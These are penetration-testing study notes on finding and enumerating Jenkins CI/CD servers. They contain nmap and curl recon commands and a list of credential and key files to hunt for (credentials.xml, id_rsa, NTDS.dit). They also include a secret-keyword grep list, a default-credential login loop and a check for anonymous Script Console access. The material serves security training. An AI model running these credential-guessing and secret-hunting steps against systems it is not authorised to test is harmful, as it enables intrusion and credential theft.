```markdown
---
tags:
  - cpts
  - penetration-testing
  - jenkins-discovery-enumeration
date: "2023-10-15"
status: complete
difficulty: intermediate
---

# Jenkins Discovery & Enumeration

> **🎯 Objective:** Master the identification, enumeration, and reconnaissance techniques for Jenkins CI/CD automation servers to uncover development infrastructure attack surfaces, authentication mechanisms, and administrative interfaces in enterprise environments.

## Overview

Jenkins represents a critical attack surface in enterprise development environments, serving as the central automation hub for continuous integration and continuous deployment (CI/CD) pipelines. With over 86,000 companies using Jenkins and widespread deployment across internal networks, Jenkins often provides high-privilege access to development infrastructure and SYSTEM/root level execution context.

**Key Concepts:**
- Jenkins Architecture
- Service Detection & Enumeration
- Authentication Mechanisms
- Build System Analysis

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV -p 8080,8443,5000,50000,9000,8000,8180 target.com
```

### Service-Specific Enumeration
```bash
nmap --script http-enum -p 8080 target.com
nmap --script http-title -p 8080 target.com

curl -I http://target.com:8080/
curl -s http://target.com:8080/ | grep -i jenkins
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Anonymous Script Console access | Full control over Jenkins server | Critical |
| Default credentials (admin:admin) | Easy to exploit, no authentication required | High |
| Exposed credential stores | Sensitive data exposure | High |
| Unauthenticated build triggering | Unauthorized code execution in CI/CD pipelines | Medium |

### Misconfiguration Checklist
- [ ] Anonymous Script Console access
- [ ] Default credentials (admin:admin)
- [ ] Exposed credential stores
- [ ] Unrestricted agent registration

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Authentication Bypass Testing
```bash
for cred in "admin:admin" "jenkins:jenkins"; do
    username=$(echo $cred | cut -d':' -f1)
    password=$(echo $cred | cut -d':' -f2)

    response=$(curl -s -u "$username:$password" \
        -c cookies.txt \
        "http://target.com:8080/me/api/json" \
        -w "%{http_code}")

    if [[ $response == *"200"* ]]; then
        echo "[+] Valid credentials found: $username:$password"
        break
    fi
done
```

### Attack Vector 2: Pipeline Privilege Escalation
```bash
curl -s "http://target.com:8080/script" | grep -q "Script Console" && \
  echo "[!] CRITICAL: Anonymous Script Console access!"
```

---

## 🧠 Phase 4: Infrastructure Mapping

### Agent Discovery & Configuration
```bash
nmap -sV -p 5000 target-range | grep -i "jenkins\|jnlp"
```

### Integration Analysis
```bash
integration_indicators=(
    "git"                  # Source control
    "docker"              # Containerization
    "kubernetes"          # Orchestration
    "aws"                 # Cloud deployment
    "ansible"             # Configuration management
    "terraform"           # Infrastructure as code
    "sonarqube"           # Code quality
    "nexus"               # Artifact repository
)

for tool in "${integration_indicators[@]}"; do
    curl -s -b cookies.txt "http://jenkins.inlanefreight.local:8000/configure" | \
      grep -qi "$tool" && echo "[+] $tool integration detected"
done
```

---

## Risk Assessment Framework

### Jenkins Security Priorities

#### Critical Findings
```bash
critical_checks=(
    "Anonymous Script Console access"
    "Default credentials (admin:admin)"
    "Exposed credential stores"
)

for check in "${critical_checks[@]}"; do
    case "$check" in
        "Anonymous Script Console access")
            curl -s "http://jenkins.inlanefreight.local:8000/script" | \
              grep -q "Script Console" && echo "[!] CRITICAL: $check"
            ;;
        "Default credentials (admin:admin)")
            # Check for default credentials
            ;;
    esac
done
```

---

## Next Steps

After Jenkins enumeration, proceed to:
1. **[Jenkins Attacks & Exploitation](jenkins-attacks.md)** - Script Console abuse and RCE
2. **[CI/CD Pipeline Security](cicd-security.md)** - Build process manipulation
3. **[GitLab Discovery](gitlab-discovery.md)** - Source code management reconnaissance

**💡 Key Takeaway:** Jenkins enumeration focuses on CI/CD infrastructure reconnaissance, authentication bypass discovery, and build system analysis. Enterprise environments frequently contain Jenkins instances with weak security configurations, making systematic enumeration crucial for identifying development infrastructure attack vectors and supply chain compromise opportunities.
```